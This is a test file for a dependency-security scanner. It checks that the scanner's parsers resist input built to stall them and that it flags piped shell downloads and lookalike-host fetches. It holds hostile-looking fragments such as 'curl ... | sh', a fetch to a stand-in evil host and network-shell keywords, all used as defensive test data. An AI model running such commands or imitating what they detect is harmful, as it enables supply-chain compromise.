/**
 * depguard reads text written by attackers. A pattern that can be kept busy lets a
 * package run out the clock: the install hook gives no answer and the install goes on.
 * Every function that reads such text must finish quickly on input built to stall it.
 */
import { describe, it } from 'node:test'
import assert from 'node:assert/strict'
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { auditWorkspace } from '../src/workspace-audit.js'
import { scanEntries } from '../src/code-analysis.js'
import { diffEntries } from '../src/code-diff.js'
import { analyzeScripts } from '../src/script-analysis.js'
import { extractImports, extractStyleImports } from '../src/sweep.js'
import { runtimeImports } from '../src/reach.js'
import { checkLicenseCompatibility } from '../src/license.js'
import { matchesCompromisedRange } from '../src/semver.js'
import { parseMinAge } from '../src/release-age.js'
import { hostIn, inOrder, urlHost } from '../src/text-match.js'

const SIZE = 60_000
const LIMIT_MS = 2_000
const PIECES = ['\n', ' ', '\t', '/*', '//', '\n//', '"', '\\x41', '(', '-', '+', '|', '&&', 'curl ', 'curl -o ', 'wget |', 'ssh ', 'child_process', 'exec', 'atob(',
  'import ', 'import a ', '\nimport a ', ';import a ', '\nexport {', 'from "', 'export ', 'from ', 'require(', '@import ', 'http://', ' OR ', ' AND ', '1.', '1 ']

const file = (content: string) => [{ filename: 'index.js', content }]
const READERS: Record<string, (text: string) => unknown> = {
  'package code': t => scanEntries(file(t), 'x', []),
  'release comparison': t => diffEntries(file('a'), file(t)),
  'install scripts': t => analyzeScripts({ postinstall: t }),
  'imports': t => extractImports(t),
  'style imports': t => extractStyleImports(t),
  'runtime imports': t => runtimeImports(t),
  'license': t => checkLicenseCompatibility(t, 'MIT'),
  'version': t => matchesCompromisedRange(t, '= 1.0.0'),
  'version range': t => matchesCompromisedRange('1.0.0', t),
  'waiting time': t => parseMinAge(t),
}

describe('hostile input', () => {
  for (const [name, read] of Object.entries(READERS)) {
    it(`${name}: no input keeps it busy`, () => {
      for (const start of ['', '9', 'import ']) for (const piece of PIECES) {
        const text = start + piece.repeat(SIZE / piece.length) + '!'
        const begin = performance.now()
        try { read(text) } catch { /* only the time matters here */ }
        const ms = performance.now() - begin
        assert.ok(ms < LIMIT_MS, `${JSON.stringify(start + piece)} repeated took ${Math.round(ms)} ms`)
      }
    })
  }
})

describe('hostile repository', () => {
  it('no agent settings or instructions keep the workspace audit busy', () => {
    const dir = mkdtempSync(join(tmpdir(), 'depguard-hostile-'))
    try {
      mkdirSync(join(dir, '.claude'))
      for (const piece of ['curl ', 'curl a|', 'iwr ', 'irm |', 'Buffer.from(', 'python -c "', '\\x41', 'a.', '$A/', '\u{E0041}', '\u{1F3F4}\u{E0041}', '\u200b']) {
        const text = piece.repeat(Math.floor(SIZE / piece.length))
        writeFileSync(join(dir, '.claude/settings.json'), JSON.stringify({ hooks: { a: [{ command: text }] } }))
        writeFileSync(join(dir, 'CLAUDE.md'), text)
        const begin = performance.now()
        auditWorkspace(dir)
        const ms = performance.now() - begin
        assert.ok(ms < LIMIT_MS, `${JSON.stringify(piece)} repeated took ${Math.round(ms)} ms`)
      }
    } finally { rmSync(dir, { recursive: true, force: true }) }
  })
})

describe('text matching', () => {
  it('inOrder finds the parts in order and on one line', () => {
    const m = inOrder(/curl\s/i, /\|/, /sh/)
    assert.equal(m.test('echo a\nCURL -s https://x.invalid | sh'), true)
    assert.equal(m.test('sh | curl x'), false)
    assert.equal(m.test('curl x\n| sh'), false)
    assert.deepEqual(m.exec('a\nb curl x | sh'), { index: 4, 0: 'curl x | sh' })
  })

  it('a trusted name inside another address is not trusted', () => {
    assert.equal(hostIn(urlHost('https://api.github.com/x'), 'github.com'), true)
    for (const url of ['https://github.com.evil.invalid/x', 'https://evil.invalid/github.com', 'https://github.com@evil.invalid/', 'https://notgithub.com/']) {
      assert.equal(hostIn(urlHost(url), 'github.com'), false, url)
      if (!url.includes('@')) assert.ok(scanEntries(file(`fetch('${url}')`), 'x', []).length > 0, url)
    }
    const network = (s: string) => analyzeScripts({ postinstall: s }).risks.some(r => r.pattern.startsWith('https?'))
    assert.equal(network('node get.js https://github.com/a/b'), false)
    assert.equal(network('node get.js https://github.com.evil.invalid/a'), true)
  })
})

describe('text written twice as XML', () => {
  it('is decoded once', () => {
    const dir = mkdtempSync(join(tmpdir(), 'depguard-xml-'))
    try {
      mkdirSync(join(dir, '.idea/runConfigurations'), { recursive: true })
      writeFileSync(join(dir, '.idea/runConfigurations/a.xml'), '<component><configuration name="a" type="ShConfigurationType"><option name="SCRIPT_TEXT" value="echo &amp;apos;hi&amp;lt;" /></configuration></component>')
      assert.deepEqual(auditWorkspace(dir).findings.map(f => f.command), ['echo &apos;hi&lt;'])
    } finally { rmSync(dir, { recursive: true, force: true }) }
  })
})
